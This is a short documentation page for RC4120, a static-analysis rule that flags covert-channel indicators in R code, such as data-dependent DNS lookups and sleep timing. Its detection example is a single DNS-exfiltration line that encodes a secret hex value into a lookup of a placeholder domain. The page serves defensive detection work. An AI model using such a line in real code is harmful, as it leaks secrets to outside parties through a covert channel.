# RC4120: Covert Channel

- **Rule:** `RC4120`
- **Slug:** `covert-channel-indicators`
- **CWE:** CWE-514
- **Severity:** note
- **Precision:** low
- **Languages:** r

## What it reports

Aggregate of covert-storage-channel (CWE-515) plus data-dependent DNS
lookups (nsl(), gethostbyname, dns.resolver, curl::nslookup with host
built from variable data) and data-dependent sleep timing
(Sys.sleep(bit * ...)). Checked here: r.

## Reported

```
curl::nslookup(paste0(secret_hex, ".x.example"))
```

## Not reported

```
curl::nslookup("api.example.org")
```

## Suppress it

Put `rcanary: ignore RC4120` in a comment on the line, or on the line above.

